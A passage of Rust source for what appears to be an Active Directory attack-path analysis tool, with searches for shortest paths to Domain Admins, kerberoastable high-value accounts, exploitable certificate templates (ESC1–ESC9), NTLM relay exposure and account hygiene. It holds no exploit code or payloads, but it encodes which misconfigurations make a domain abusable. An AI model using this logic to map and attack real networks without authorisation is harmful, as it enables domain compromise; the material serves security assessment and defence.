                .filter(|edge| edge.kind == EdgeKind::HasSession)
                .map(|edge| edge.id)
                .collect::<Vec<_>>();
            ui_set_center_edges(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::CertificateEsc => {
            let findings = cert_esc_findings(graph);
            let text = format_cert_findings(&findings, OutputFormat::Table)?;
            state.set_center(search.title, ui_lines_from_text(&text), UiStats::default());
        }
        UiPrebuiltAction::DomainUsersExposure(kind) => {
            let ids = ui_domain_users_exposure_edges(graph, kind);
            ui_set_center_edges(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::PathsFromDomainUsers => {
            let starts = ui_domain_users_groups(graph);
            ui_set_prioritized_tier_zero_paths(graph, state, search.title, starts)?;
        }
        UiPrebuiltAction::DomainAdminSessionsOutsideDcs => {
            let ids = ui_domain_admin_sessions_outside_dcs(graph);
            ui_set_center_edges(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::KerberoastableHighValue => {
            let high_value = ui_effective_high_value_principals(graph);
            let ids = graph
                .nodes
                .iter()
                .filter(|node| node.kind == NodeKind::User)
                .filter(|node| graph.node_enabled(node.id) == Some(true))
                .filter(|node| node.flags.contains(NodeFlags::KERBEROASTABLE))
                .filter(|node| high_value.contains(&node.id))
                .map(|node| node.id)
                .collect::<Vec<_>>();
            ui_set_center_nodes(graph, state, search.title, &ids)?;
        }
        UiPrebuiltAction::KerberoastableMostPrivileges => {
            let ranked = ui_kerberoastable_privilege_ranking(graph);
            ui_set_center_ranked_nodes(graph, state, search.title, &ranked)?;
        }
        UiPrebuiltAction::PathsToDomainAdmins => {
            let targets = blood_domain_admin_groups(graph).into_iter().collect();
            ui_set_shortest_paths(
                graph,
                state,
                search.title,
                ui_default_path_starts(graph),
                targets,
            )?;
        }
        UiPrebuiltAction::Certificate(kind) => {
            ui_run_certificate_search(graph, state, search.title, kind)?;
        }
        UiPrebuiltAction::Hygiene(kind) => {
            ui_run_hygiene_search(graph, state, search.title, kind)?;
        }
        UiPrebuiltAction::Ntlm(kind) => {
            ui_run_ntlm_search(graph, state, search.title, kind)?;
        }
    }
    Ok(())
}

fn ui_set_query_input(state: &mut UiState, query: &str) {
    state.query = query.to_owned();
    state.query_cursor = ui_char_count(&state.query);
}

fn ui_unquote(value: &str) -> String {
    let trimmed = value.trim();
    if trimmed.len() >= 2 {
        let first = trimmed.as_bytes()[0] as char;
        let last = trimmed.as_bytes()[trimmed.len() - 1] as char;
        if (first == '"' && last == '"') || (first == '\'' && last == '\'') {
            return trimmed[1..trimmed.len() - 1].replace("\\\"", "\"");
        }
    }
    trimmed.to_owned()
}

fn ui_set_shortest_paths(
    graph: &Graph,
    state: &mut UiState,
    title: &str,
    starts: Vec<NodeId>,
    targets: Vec<NodeId>,
) -> Result<()> {
    if starts.is_empty() || targets.is_empty() {
        state.set_center(
            title,
            vec![format!(
                "No paths found; starts={} targets={}",
                starts.len(),
                targets.len()
            )],
            UiStats::default(),
        );
        return Ok(());
    }
    let paths = ui_shortest_paths_per_source(graph, &starts, &targets, 8, 25);
    ui_set_center_paths(graph, state, title, &paths)
}

fn ui_shortest_paths_per_source(
    graph: &Graph,
    starts: &[NodeId],
    targets: &[NodeId],
    max_depth: usize,
    per_source_limit: usize,
) -> Vec<PathResult> {
    let mut paths = Vec::new();
    for start in starts {
        let source_targets = targets
            .iter()
            .copied()
            .filter(|target| target != start)
            .collect::<Vec<_>>();
        if source_targets.is_empty() {
            continue;
        }
        let mut source_paths = shortest_paths(
            graph,
            &[*start],
            &source_targets,
            PathOptions {
                profile: EdgeProfile::Attack,
                max_depth,
                limit: per_source_limit,
            },
        );
        source_paths.retain(|path| !path.edges.is_empty());
        paths.extend(source_paths);
    }
    paths
}

fn ui_set_prioritized_tier_zero_paths(
    graph: &Graph,
    state: &mut UiState,
    title: &str,
    starts: Vec<NodeId>,
) -> Result<()> {
    let target_tiers = ui_tier_zero_target_priorities(graph);
    let target_count = target_tiers.iter().map(Vec::len).sum::<usize>();
    if starts.is_empty() || target_count == 0 {
        state.set_center(
            title,
            vec![format!(
                "No paths found; starts={} targets={target_count}",
                starts.len()
            )],
            UiStats::default(),
        );
        return Ok(());
    }

    let paths = ui_prioritized_tier_zero_paths(graph, &starts, &target_tiers, 8, 25);
    ui_set_center_paths(graph, state, title, &paths)
}

fn ui_prioritized_tier_zero_paths(
    graph: &Graph,
    starts: &[NodeId],
    target_tiers: &[Vec<NodeId>],
    max_depth: usize,
    per_source_limit: usize,
) -> Vec<PathResult> {
    let mut paths = Vec::new();
    for start in starts {
        for tier in target_tiers {
            let targets = tier
                .iter()
                .copied()
                .filter(|target| target != start)
                .collect::<Vec<_>>();
            if targets.is_empty() {
                continue;
            }
            let mut tier_paths = shortest_paths(
                graph,
                &[*start],
                &targets,
                PathOptions {
                    profile: EdgeProfile::Attack,
                    max_depth,
                    limit: per_source_limit,
                },
            );
            tier_paths.retain(|path| !path.edges.is_empty());
            if !tier_paths.is_empty() {
                paths.extend(tier_paths);
                break;
            }
        }
    }
    paths
}

fn ui_non_high_value_path_starts(starts: Vec<NodeId>, target_tiers: &[Vec<NodeId>]) -> Vec<NodeId> {
    let targets = target_tiers
        .iter()
        .flatten()
        .copied()
        .collect::<BTreeSet<_>>();
    starts
        .into_iter()
        .filter(|start| !targets.contains(start))
        .collect()
}

fn ui_tier_zero_target_priorities(graph: &Graph) -> Vec<Vec<NodeId>> {
    let mut assigned = BTreeSet::new();
    let mut tier = |ids: Vec<NodeId>| {
        ids.into_iter()
            .filter(|id| assigned.insert(*id))
            .collect::<Vec<_>>()
    };

    let domains = tier(
        graph
            .nodes
            .iter()
            .filter(|node| node.kind == NodeKind::Domain)
            .map(|node| node.id)
            .collect(),
    );
    let domain_controllers = tier(
        graph
            .nodes
            .iter()
            .filter(|node| node.kind == NodeKind::Computer)
            .filter(|node| ui_is_effective_domain_controller(graph, node.id))
            .map(|node| node.id)
            .collect(),
    );
    let domain_admin_groups = blood_domain_admin_groups(graph);
    let domain_admin_members = blood_recursive_members(graph, &domain_admin_groups);
    let domain_admin_users = tier(
        domain_admin_members
            .iter()
            .filter(|id| {
                graph
                    .node(**id)
                    .is_some_and(|node| node.kind == NodeKind::User)
            })
            .copied()
            .collect(),
    );
    let domain_admin_groups = tier(domain_admin_groups.into_iter().collect());
    let other_tier_zero = tier(ui_high_value_target_nodes(graph));

    vec![
        domains,
        domain_controllers,
        domain_admin_users,
        domain_admin_groups,
        other_tier_zero,
    ]
}

fn ui_set_domain_admins(graph: &Graph, state: &mut UiState, title: &str) -> Result<()> {
    let admin_groups = blood_domain_admin_groups(graph);
    let admin_members = blood_recursive_members(graph, &admin_groups);
    let mut group_ids = admin_groups.iter().copied().collect::<Vec<_>>();
    let mut member_ids = admin_members
        .difference(&admin_groups)
        .copied()
        .collect::<Vec<_>>();
    ui_sort_node_ids(graph, &mut group_ids);
    ui_sort_node_ids(graph, &mut member_ids);

    let mut rows = Vec::new();
    for id in &group_ids {
        let mut row = UiSpanLine {
            text: "Admin group  ".to_owned(),
            spans: Vec::new(),
        };
        ui_append_node_ref(graph, state, *id, &mut row);
        rows.push(row);
    }
    for id in &member_ids {
        let mut row = UiSpanLine {
            text: "Member       ".to_owned(),
            spans: Vec::new(),
        };
        ui_append_node_ref(graph, state, *id, &mut row);
        rows.push(row);
    }

    if rows.is_empty() {
        state.set_center(
            title,
            vec!["No entries found".to_owned()],
            UiStats::default(),
        );
        return Ok(());
    }

    state.selected = member_ids
        .first()
        .copied()
        .or_else(|| group_ids.first().copied());
    let mut unique_ids = group_ids;
    unique_ids.extend(member_ids);
    unique_ids.sort_unstable();
    unique_ids.dedup();
    state.set_center(
        title,
        rows.iter().map(|row| row.text.clone()).collect(),
        ui_stats_for_nodes(graph, &unique_ids),
    );
    state.center_spans = rows
        .into_iter()
        .enumerate()
        .map(|(idx, row)| (idx, row.spans))
        .collect();
    Ok(())
}

fn ui_high_value_target_nodes(graph: &Graph) -> Vec<NodeId> {
    let mut targets = BTreeSet::new();
    targets.extend(graph.bitmap("high_value"));
    targets.extend(graph.bitmap("tier_zero"));
    targets.into_iter().collect()
}

fn ui_effective_high_value_principals(graph: &Graph) -> BTreeSet<NodeId> {
    let roots = ui_high_value_target_nodes(graph)
        .into_iter()
        .collect::<BTreeSet<_>>();
    blood_recursive_members(graph, &roots)
}

fn ui_node_has_effective_bitmap(graph: &Graph, id: NodeId, bitmap: &str) -> bool {
    graph.has_effective_bitmap(id, bitmap)
}

fn ui_domain_users_groups(graph: &Graph) -> Vec<NodeId> {
    graph
        .nodes
        .iter()
        .filter(|node| node.kind == NodeKind::Group)
        .filter(|node| {
            let sid = node
                .sid
                .or(node.object_id)
                .map(|value| graph.str(value))
                .unwrap_or_default();
            let short_name = graph
                .node_name(node.id)
                .split('@')
                .next()
                .unwrap_or_default()
                .trim();
            sid.ends_with("-513") || short_name.eq_ignore_ascii_case("DOMAIN USERS")
        })
        .map(|node| node.id)
        .collect()
}

fn ui_domain_users_exposure_edges(graph: &Graph, exposure: UiDomainUsersExposure) -> Vec<EdgeId> {
    let domain_users = ui_domain_users_groups(graph)
        .into_iter()
        .collect::<BTreeSet<_>>();
    graph
        .edges
        .iter()
        .filter(|edge| domain_users.contains(&edge.src))
        .filter(|edge| match exposure {
            UiDomainUsersExposure::LocalAdmin => edge.kind == EdgeKind::AdminTo,
            UiDomainUsersExposure::ReadLaps => matches!(
                edge.kind,
                EdgeKind::ReadLAPSPassword | EdgeKind::SyncLAPSPassword
            ),
            UiDomainUsersExposure::RdpWorkstations => {
                edge.kind == EdgeKind::CanRDP && !ui_computer_is_server(graph, edge.dst)
            }
            UiDomainUsersExposure::RdpServers => {
                edge.kind == EdgeKind::CanRDP && ui_computer_is_server(graph, edge.dst)
            }
            UiDomainUsersExposure::DangerousPrivileges => {
                is_attack_edge(edge.kind)
                    && !matches!(edge.kind, EdgeKind::MemberOf | EdgeKind::HasSession)
            }
        })
        .map(|edge| edge.id)
        .collect()
}

fn ui_computer_is_server(graph: &Graph, id: NodeId) -> bool {
    let Some(node) = graph.node(id) else {
        return false;
    };
    if node.kind != NodeKind::Computer {
        return false;
    }
    graph.is_effective_domain_controller(id)
        || blood_string_prop(graph, id, &["operatingsystem", "os"])
            .is_some_and(|os| os.to_ascii_lowercase().contains("server"))
}

fn ui_domain_admin_sessions_outside_dcs(graph: &Graph) -> Vec<EdgeId> {
    let admin_users = blood_recursive_members(graph, &blood_domain_admin_groups(graph));
    graph
        .edges
        .iter()
        .filter(|edge| edge.kind == EdgeKind::HasSession)
        .filter(|edge| admin_users.contains(&edge.dst))
        .filter(|edge| {
            graph
                .node(edge.src)
                .is_some_and(|node| node.kind == NodeKind::Computer)
        })
        .filter(|edge| {
            graph
                .node(edge.src)
                .is_some_and(|node| !graph.is_effective_domain_controller(node.id))
        })
        .map(|edge| edge.id)
        .collect()
}

fn ui_kerberoastable_privilege_ranking(graph: &Graph) -> Vec<(NodeId, usize)> {
    let mut ranked = graph
        .nodes
        .iter()
        .filter(|node| node.kind == NodeKind::User)
        .filter(|node| graph.node_enabled(node.id) == Some(true))
        .filter(|node| node.flags.contains(NodeFlags::KERBEROASTABLE))
        .filter_map(|node| {
            let count = graph
                .outgoing_edges(node.id)
                .filter(|edge| {
                    is_attack_edge(edge.kind)
                        && !matches!(edge.kind, EdgeKind::MemberOf | EdgeKind::HasSession)
                })
                .count();
            (count > 0).then_some((node.id, count))
        })
        .collect::<Vec<_>>();
    ranked.sort_by(|(left_id, left_count), (right_id, right_count)| {
        right_count
            .cmp(left_count)
            .then_with(|| graph.node_name(*left_id).cmp(graph.node_name(*right_id)))
    });
    ranked
}

fn ui_set_center_ranked_nodes(
    graph: &Graph,
    state: &mut UiState,
    title: &str,
    ranked: &[(NodeId, usize)],
) -> Result<()> {
    if ranked.is_empty() {
        state.set_center(
            title,
            vec!["No entries found".to_owned()],
            UiStats::default(),
        );
        return Ok(());
    }
    let ids = ranked.iter().map(|(id, _)| *id).collect::<Vec<_>>();
    let mut rows = Vec::with_capacity(ranked.len());
    for (id, count) in ranked {
        let mut row = UiSpanLine {
            text: format!("{count:>4} privileges  "),
            spans: Vec::new(),
        };
        ui_append_node_ref(graph, state, *id, &mut row);
        rows.push(row);
    }
    state.set_center(
        title,
        rows.iter().map(|row| row.text.clone()).collect(),
        ui_stats_for_nodes(graph, &ids),
    );
    state.center_spans = rows
        .into_iter()
        .enumerate()
        .map(|(idx, row)| (idx, row.spans))
        .collect();
    Ok(())
}

fn ui_run_certificate_search(
    graph: &Graph,
    state: &mut UiState,
    title: &str,
    search: UiCertificateSearch,
) -> Result<()> {
    match search {
        UiCertificateSearch::PkiHierarchy => {
            let edges = graph
                .edges
                .iter()
                .filter(|edge| {
                    ui_is_certificate_or_policy_node(graph, edge.src)
                        && ui_is_certificate_or_policy_node(graph, edge.dst)
                })
                .map(|edge| edge.id)
                .collect::<Vec<_>>();
            if edges.is_empty() {
                let nodes = graph
                    .nodes
                    .iter()
                    .filter(|node| ui_is_certificate_or_policy_node(graph, node.id))
                    .map(|node| node.id)
                    .collect::<Vec<_>>();
                ui_set_center_nodes(graph, state, title, &nodes)?;
            } else {
                ui_set_center_edges(graph, state, title, &edges)?;
            }
        }
        UiCertificateSearch::CaManagers => {
            let ids = graph
                .edges
                .iter()
                .filter(|edge| {
                    matches!(edge.kind, EdgeKind::ManageCA | EdgeKind::ManageCertificates)
                })
                .map(|edge| edge.id)
                .collect::<Vec<_>>();
            ui_set_center_edges(graph, state, title, &ids)?;
        }
        UiCertificateSearch::DcWeakBinding => {
            let ids = ui_domain_controllers(graph)
                .filter(|id| ui_dc_has_weak_certificate_binding(graph, *id))
                .collect::<Vec<_>>();
            ui_set_center_nodes(graph, state, title, &ids)?;
        }
        UiCertificateSearch::DcUpnMapping => {
            let ids = ui_domain_controllers(graph)
                .filter(|id| ui_dc_has_upn_certificate_mapping(graph, *id))
                .collect::<Vec<_>>();
            ui_set_center_nodes(graph, state, title, &ids)?;
        }
        UiCertificateSearch::IssuancePolicyPermissions => {
            let ids = graph
                .edges
                .iter()
                .filter(|edge| is_acl_edge(edge.kind))
                .filter(|edge| ui_is_issuance_policy(graph, edge.dst))
                .filter(|edge| !blood_is_default_admin_principal(graph, edge.src))
                .map(|edge| edge.id)
                .collect::<Vec<_>>();
            ui_set_center_edges(graph, state, title, &ids)?;
        }
        enrollment_search => {
            let ids = ui_certificate_enrollment_edges(graph, |template| match enrollment_search {
                UiCertificateSearch::PublishedEnrollment => true,
                UiCertificateSearch::Esc1Enrollment => {
                    ui_cert_template_has_check(graph, template, "ESC1")
                }
                UiCertificateSearch::Esc2Enrollment => {
                    ui_cert_template_has_check(graph, template, "ESC2")
                }
                UiCertificateSearch::EnrollmentAgentEnrollment => {
                    ui_cert_template_has_check(graph, template, "ESC3")
                }
                UiCertificateSearch::NoSecurityExtensionEnrollment => {
                    ui_cert_template_has_check(graph, template, "ESC9")
                }
                UiCertificateSearch::UserSpecifiedSanEnrollment => {
                    ui_template_has_user_specified_san_ca(graph, template)
                }
                UiCertificateSearch::OidGroupLinkEnrollment => {
                    ui_template_has_oid_group_link(graph, template)
                }
                _ => false,
            });
            ui_set_center_edges(graph, state, title, &ids)?;
        }
    }
    Ok(())
}

fn ui_certificate_enrollment_edges(
    graph: &Graph,
    predicate: impl Fn(NodeId) -> bool,
) -> Vec<EdgeId> {
    graph
        .edges
        .iter()
        .filter(|edge| matches!(edge.kind, EdgeKind::Enroll | EdgeKind::AutoEnroll))
        .filter(|edge| {
            graph
                .node(edge.dst)
                .is_some_and(|node| node.kind == NodeKind::CertTemplate)
        })
        .filter(|edge| ui_cert_template_is_published(graph, edge.dst))
        .filter(|edge| predicate(edge.dst))
        .map(|edge| edge.id)
        .collect()
}

fn ui_cert_template_is_published(graph: &Graph, id: NodeId) -> bool {
    graph.incoming_edges(id).any(|edge| {
        matches!(edge.kind, EdgeKind::Enroll | EdgeKind::AutoEnroll)
            || ui_edge_raw_kind(graph, edge.id).is_some_and(|kind| kind.contains("PUBLISHED"))
    }) || graph
        .outgoing_edges(id)
        .any(|edge| ui_edge_raw_kind(graph, edge.id).is_some_and(|kind| kind.contains("PUBLISHED")))
        || blood_string_prop(graph, id, &["cas", "certificateauthorities", "publishedto"])
            .is_some_and(|value| {
                let value = value.trim();
                !value.is_empty() && value != "[]" && !value.eq_ignore_ascii_case("null")
            })
}

fn ui_cert_template_has_check(graph: &Graph, id: NodeId, check: &str) -> bool {
    let edge_kind = match check {
        "ESC1" => Some(EdgeKind::ESC1),
        "ESC2" => Some(EdgeKind::ESC2),
        "ESC3" => Some(EdgeKind::ESC3),
        "ESC9" => Some(EdgeKind::ESC9),
        _ => None,
    };
    if edge_kind.is_some_and(|kind| {
        graph
            .incoming_edges(id)
            .chain(graph.outgoing_edges(id))
            .any(|edge| edge.kind == kind)
    }) || blood_bool_prop(graph, id, &[check])
    {
        return true;
    }
    let props = node_props_text(graph, id);
    match check {
        "ESC1" => {
            props_boolish(&props, &["enrolleesuppliessubject", "supplysubject"])
                && props_contains_any(
                    &props,
                    &[
                        "client authentication",
                        "1.3.6.1.5.5.7.3.2",
                        "smart card logon",
                        "1.3.6.1.4.1.311.20.2.2",
                        "pkinit",
                    ],
                )
                && !blood_bool_prop(graph, id, &["requiresmanagerapproval", "managerapproval"])
                && ui_i64_prop(
                    graph,
                    id,
                    &["authorizedsignatures", "authorizedsignaturecount"],
                )
                .unwrap_or(0)
                    == 0
        }
        "ESC2" => {
            props_contains_any(&props, &["any purpose", "2.5.29.37.0"])
                && !blood_bool_prop(graph, id, &["requiresmanagerapproval", "managerapproval"])
                && ui_i64_prop(
                    graph,
                    id,
                    &["authorizedsignatures", "authorizedsignaturecount"],
                )
                .unwrap_or(0)
                    == 0
        }
        "ESC3" => {
            props_contains_any(
                &props,
                &[
                    "certificate request agent",
                    "1.3.6.1.4.1.311.20.2.1",
                    "enrollment agent",
                ],
            ) && !blood_bool_prop(graph, id, &["requiresmanagerapproval", "managerapproval"])
        }
        "ESC9" => props_boolish(&props, &["nosecurityextension", "nosecurityextensionflag"]),
        _ => false,
    }
}

fn ui_template_has_user_specified_san_ca(graph: &Graph, template: NodeId) -> bool {
    let published = blood_string_prop(
        graph,
        template,
        &["cas", "certificateauthorities", "publishedto"],
    )
    .unwrap_or_default()
    .to_ascii_lowercase();
    graph
        .nodes
        .iter()
        .filter(|node| node.kind == NodeKind::EnterpriseCA)
        .filter(|node| {
            blood_bool_prop(
                graph,
                node.id,
                &[
                    "enablesan",
                    "userspecifiedsan",
                    "userspecifiessan",
                    "allowsan",
                    "isuserspecifiessanenabled",
                ],
            )
        })
        .any(|node| {
            let related_by_edge = graph
                .incoming_edges(template)
                .chain(graph.outgoing_edges(template))
                .any(|edge| {
                    (edge.src == node.id || edge.dst == node.id)
                        && ui_edge_raw_kind(graph, edge.id)
                            .is_some_and(|kind| kind.contains("PUBLISHED"))
                });
            related_by_edge
                || (!published.is_empty()
                    && (published.contains(&graph.node_name(node.id).to_ascii_lowercase())
                        || node.object_id.is_some_and(|id| {
                            published.contains(&graph.str(id).to_ascii_lowercase())
                        })))
        })
}

fn ui_template_has_oid_group_link(graph: &Graph, template: NodeId) -> bool {
    blood_string_prop(
        graph,
        template,
        &["oidgrouplink", "groupLink", "issuancepolicygrouplink"],
    )
    .is_some_and(|value| {
        let value = value.trim();
        !value.is_empty() && value != "[]" && !value.eq_ignore_ascii_case("null")
    }) || graph
        .incoming_edges(template)
        .chain(graph.outgoing_edges(template))
        .any(|edge| {
            ui_edge_raw_kind(graph, edge.id).is_some_and(|kind| kind.contains("OIDGROUPLINK"))
        })
}

fn ui_is_certificate_or_policy_node(graph: &Graph, id: NodeId) -> bool {
    graph
        .node(id)
        .is_some_and(|node| is_certificate_node(node.kind) || ui_is_issuance_policy(graph, id))
}

fn ui_is_issuance_policy(graph: &Graph, id: NodeId) -> bool {
    let Some(node) = graph.node(id) else {
        return false;
    };
    if node.kind == NodeKind::CertTemplate {
        return false;
    }
    let name = graph.node_name(id).to_ascii_lowercase();
    name.contains("issuance policy")
        || blood_string_prop(graph, id, &["type", "objecttype", "kind"])
            .is_some_and(|value| normalize_prop_key(&value) == "issuancepolicy")
        || blood_string_prop(graph, id, &["oid", "groupLink", "oidgrouplink"]).is_some()
}

fn ui_domain_controllers(graph: &Graph) -> impl Iterator<Item = NodeId> + '_ {
    graph
        .nodes
        .iter()
        .filter(|node| node.kind == NodeKind::Computer)
        .filter(|node| ui_is_effective_domain_controller(graph, node.id))
        .map(|node| node.id)
}

fn ui_is_effective_domain_controller(graph: &Graph, id: NodeId) -> bool {
    graph.is_effective_domain_controller(id)
}

fn ui_dc_has_weak_certificate_binding(graph: &Graph, id: NodeId) -> bool {
    ui_i64_prop(
        graph,
        id,
        &[
            "strongcertificatebindingenforcementraw",
            "strongcertificatebindingenforcement",
            "certificatestrongbindingenforcement",
            "strongcertificatebinding",
        ],
    )
    .is_some_and(|value| value < 2)
        || ui_bool_prop(
            graph,
            id,
            &["strongcertificatebinding", "certificatebindingenforced"],
        ) == Some(false)
}

fn ui_dc_has_upn_certificate_mapping(graph: &Graph, id: NodeId) -> bool {
    ui_bool_prop(
        graph,
        id,
        &[
            "upncertificatemapping",
            "upnmapping",
            "allowupncertificatemapping",
        ],
    ) == Some(true)
        || ui_i64_prop(
            graph,
            id,
            &["certificatemappingmethods", "certificatemappingmethodsraw"],
        )
        .is_some_and(|value| value & 0x4 != 0)
}

fn ui_run_hygiene_search(
    graph: &Graph,
    state: &mut UiState,
    title: &str,
    search: UiHygieneSearch,
) -> Result<()> {
    let effective_high_value = ui_effective_high_value_principals(graph);
    if matches!(
        search,
        UiHygieneSearch::NestedHighValueGroups | UiHygieneSearch::AbusableCrossForestTrusts
    ) {
        let edges = match search {
            UiHygieneSearch::NestedHighValueGroups => graph
                .edges
                .iter()
                .filter(|edge| edge.kind == EdgeKind::MemberOf)
                .filter(|edge| {
                    graph
                        .node(edge.src)
                        .is_some_and(|node| node.kind == NodeKind::Group)
                        && graph
                            .node(edge.dst)
                            .is_some_and(|node| node.kind == NodeKind::Group)
                })
                .filter(|edge| effective_high_value.contains(&edge.dst))
                .map(|edge| edge.id)
                .collect(),
            UiHygieneSearch::AbusableCrossForestTrusts => graph
                .edges
                .iter()
                .filter(|edge| edge.kind == EdgeKind::CrossForestTrust)
                .filter(|edge| ui_cross_forest_trust_is_abusable(graph, edge.id))
                .map(|edge| edge.id)
                .collect(),
            _ => Vec::new(),
        };
        return ui_set_center_edges(graph, state, title, &edges);
    }

    let ids = graph
        .nodes
        .iter()
        .filter(|node| match search {
            UiHygieneSearch::InactiveHighValue => {
                effective_high_value.contains(&node.id)
                    && matches!(node.kind, NodeKind::User | NodeKind::Computer)
                    && graph.node_enabled(node.id) == Some(true)
                    && blood_time_older_than_days(
                        graph,
                        node.id,
                        &["lastlogontimestamp", "lastlogon", "lastseen"],
                        60,
                    )
            }
            UiHygieneSearch::HighValueNoSmartCard => {
                effective_high_value.contains(&node.id)
                    && node.kind == NodeKind::User
                    && graph.node_enabled(node.id) == Some(true)
                    && !blood_bool_prop(graph, node.id, &["smartcardrequired"])
            }
            UiHygieneSearch::MachineAccountQuota => {
                node.kind == NodeKind::Domain
                    && ui_i64_prop(
                        graph,
                        node.id,
                        &[
                            "machineaccountquota",
                            "msdsmachineaccountquota",
                            "ms-ds-machineaccountquota",
                        ],
                    )
                    .is_some_and(|value| value > 0)
            }
            UiHygieneSearch::SmartCardPasswordNeverExpires => {
                node.kind == NodeKind::Domain
                    && ui_bool_prop(
                        graph,
                        node.id,
                        &[
                            "expirepasswordsonsmartcardonlyaccounts",
                            "expirepasswordsonsmartcardaccounts",
                        ],
                    ) == Some(false)
            }
            UiHygieneSearch::UnsupportedOperatingSystems => {
                node.kind == NodeKind::Computer
                    && graph.node_enabled(node.id) == Some(true)
                    && ui_computer_has_unsupported_os(graph, node.id)
            }
            UiHygieneSearch::PasswordNotRequired => {
                node.kind == NodeKind::User
                    && graph.node_enabled(node.id) == Some(true)
                    && blood_bool_prop(graph, node.id, &["passwordnotreqd", "passwordnotrequired"])
            }
            UiHygieneSearch::PasswordOlderThanOneYear => {
                node.kind == NodeKind::User
                    && graph.node_enabled(node.id) == Some(true)
                    && blood_time_older_than_days(
                        graph,
                        node.id,
                        &["pwdlastset", "passwordlastset"],
                        365,
                    )
            }
            UiHygieneSearch::DisabledHighValue => {
                effective_high_value.contains(&node.id)
                    && matches!(node.kind, NodeKind::User | NodeKind::Computer)
                    && graph.node_enabled(node.id) == Some(false)
            }
            UiHygieneSearch::ReversibleEncryption => {
                matches!(node.kind, NodeKind::User | NodeKind::Computer)
                    && blood_bool_prop(
                        graph,
                        node.id,
                        &[
                            "encryptedtextpwdallowed",
                            "reversibleencryption",
                            "storepasswordusingreversibleencryption",
                        ],
                    )
            }
            UiHygieneSearch::DesOnly => {
                matches!(node.kind, NodeKind::User | NodeKind::Computer)
                    && (blood_bool_prop(graph, node.id, &["usedeskeyonly", "desonly"])
                        || ui_kerberos_encryption_mask(graph, node.id)
                            .is_some_and(|mask| mask != 0 && mask & !0x3 == 0))
            }
            UiHygieneSearch::WeakKerberosEncryption => {
                matches!(node.kind, NodeKind::User | NodeKind::Computer)
                    && ui_kerberos_encryption_mask(graph, node.id)
                        .is_some_and(|mask| mask & 0x7 != 0)
            }
            UiHygieneSearch::HighValuePasswordNeverExpires => {
                effective_high_value.contains(&node.id)
                    && node.kind == NodeKind::User
                    && blood_bool_prop(graph, node.id, &["pwdneverexpires", "passwordneverexpires"])
            }
            UiHygieneSearch::AbusableCrossForestTrusts | UiHygieneSearch::NestedHighValueGroups => {
                false
            }
        })
        .map(|node| node.id)
        .collect::<Vec<_>>();
    ui_set_center_nodes(graph, state, title, &ids)
}

fn ui_cross_forest_trust_is_abusable(graph: &Graph, edge_id: EdgeId) -> bool {
    ui_edge_bool_prop(
        graph,
        edge_id,
        &[
            "sidfiltering",
            "sidfilteringenabled",
            "sidfilteringquarantined",
        ],
    ) == Some(false)
        || ui_edge_bool_prop(
            graph,
            edge_id,
            &["selectiveauthentication", "selectiveauth"],
        ) == Some(false)
        || ui_edge_bool_prop(graph, edge_id, &["tgtdelegationenabled", "tgtdelegation"])
            == Some(true)
}

fn ui_computer_has_unsupported_os(graph: &Graph, id: NodeId) -> bool {
    let Some(os) = blood_string_prop(graph, id, &["operatingsystem", "os"]) else {
        return false;
    };
    let os = os.to_ascii_lowercase();
    [
        "windows xp",
        "windows vista",
        "windows 7",
        "windows 8",
        "server 2000",
        "server 2003",
        "server 2008",
        "server 2012",
    ]
    .iter()
    .any(|unsupported| os.contains(unsupported))
}

fn ui_kerberos_encryption_mask(graph: &Graph, id: NodeId) -> Option<i64> {
    ui_i64_prop(
        graph,
        id,
        &[
            "supportedencryptiontypes",
            "msdssupportedencryptiontypes",
            "msds-supportedencryptiontypes",
        ],
    )
}

fn ui_run_ntlm_search(
    graph: &Graph,
    state: &mut UiState,
    title: &str,
    search: UiNtlmSearch,
) -> Result<()> {
    match search {
        UiNtlmSearch::CoerceAndRelayEdges => {
            let ids = graph
                .edges
                .iter()
                .filter(|edge| {
                    ui_edge_raw_kind(graph, edge.id).is_some_and(|kind| {
                        kind.contains("COERCE")
                            || kind.contains("NTLMRELAY")
                            || kind.contains("RELAYNTLM")
                    })
                })
                .map(|edge| edge.id)
                .collect::<Vec<_>>();
            ui_set_center_edges(graph, state, title, &ids)?;
        }
        UiNtlmSearch::Esc8EnterpriseCas => {
            let ids = graph
                .nodes
                .iter()
                .filter(|node| node.kind == NodeKind::EnterpriseCA)
                .filter(|node| ui_enterprise_ca_is_esc8(graph, node.id))
                .map(|node| node.id)
                .collect::<Vec<_>>();
            ui_set_center_nodes(graph, state, title, &ids)?;
        }
        UiNtlmSearch::ProtectedUsersComputers => {
            let groups = graph
                .nodes
                .iter()
                .filter(|node| node.kind == NodeKind::Group)
                .filter(|node| {
                    graph
                        .node_name(node.id)
                        .split('@')
                        .next()
                        .unwrap_or_default()
                        .trim()
                        .eq_ignore_ascii_case("PROTECTED USERS")
                })
                .map(|node| node.id)
                .collect::<BTreeSet<_>>();
            let members = blood_recursive_members(graph, &groups);
            let ids = members
                .into_iter()
                .filter(|id| {
                    graph
                        .node(*id)
                        .is_some_and(|node| node.kind == NodeKind::Computer)
                })
                .collect::<Vec<_>>();
            ui_set_center_nodes(graph, state, title, &ids)?;
        }
        UiNtlmSearch::DcsRelayToLdap => {
            let ids = ui_domain_controllers(graph)
                .filter(|id| ui_dc_is_relayable_to_ldap(graph, *id))
                .collect::<Vec<_>>();
            ui_set_center_nodes(graph, state, title, &ids)?;
        }
        UiNtlmSearch::WebClientRunning => {
            let ids = graph
                .nodes
                .iter()
                .filter(|node| node.kind == NodeKind::Computer)
                .filter(|node| {
                    blood_bool_prop(
                        graph,
                        node.id,
                        &["webclientrunning", "iswebclientrunning", "webclientservice"],
                    )
                })
                .map(|node| node.id)
                .collect::<Vec<_>>();
            ui_set_center_nodes(graph, state, title, &ids)?;
        }
        UiNtlmSearch::InboundSmbSigningNotRequired => {
            let ids = graph
                .nodes
                .iter()
                .filter(|node| node.kind == NodeKind::Computer)
                .filter(|node| {
                    ui_bool_prop(
                        graph,
                        node.id,
                        &[
                            "smbsigning",
                            "smbsigningrequired",
                            "requiresmbsigning",
                            "inboundsmbsigningrequired",
                        ],
                    ) == Some(false)
                })
                .map(|node| node.id)
                .collect::<Vec<_>>();
            ui_set_center_nodes(graph, state, title, &ids)?;
        }
    }
    Ok(())
}

fn ui_enterprise_ca_is_esc8(graph: &Graph, id: NodeId) -> bool {
    graph
        .incoming_edges(id)
        .chain(graph.outgoing_edges(id))
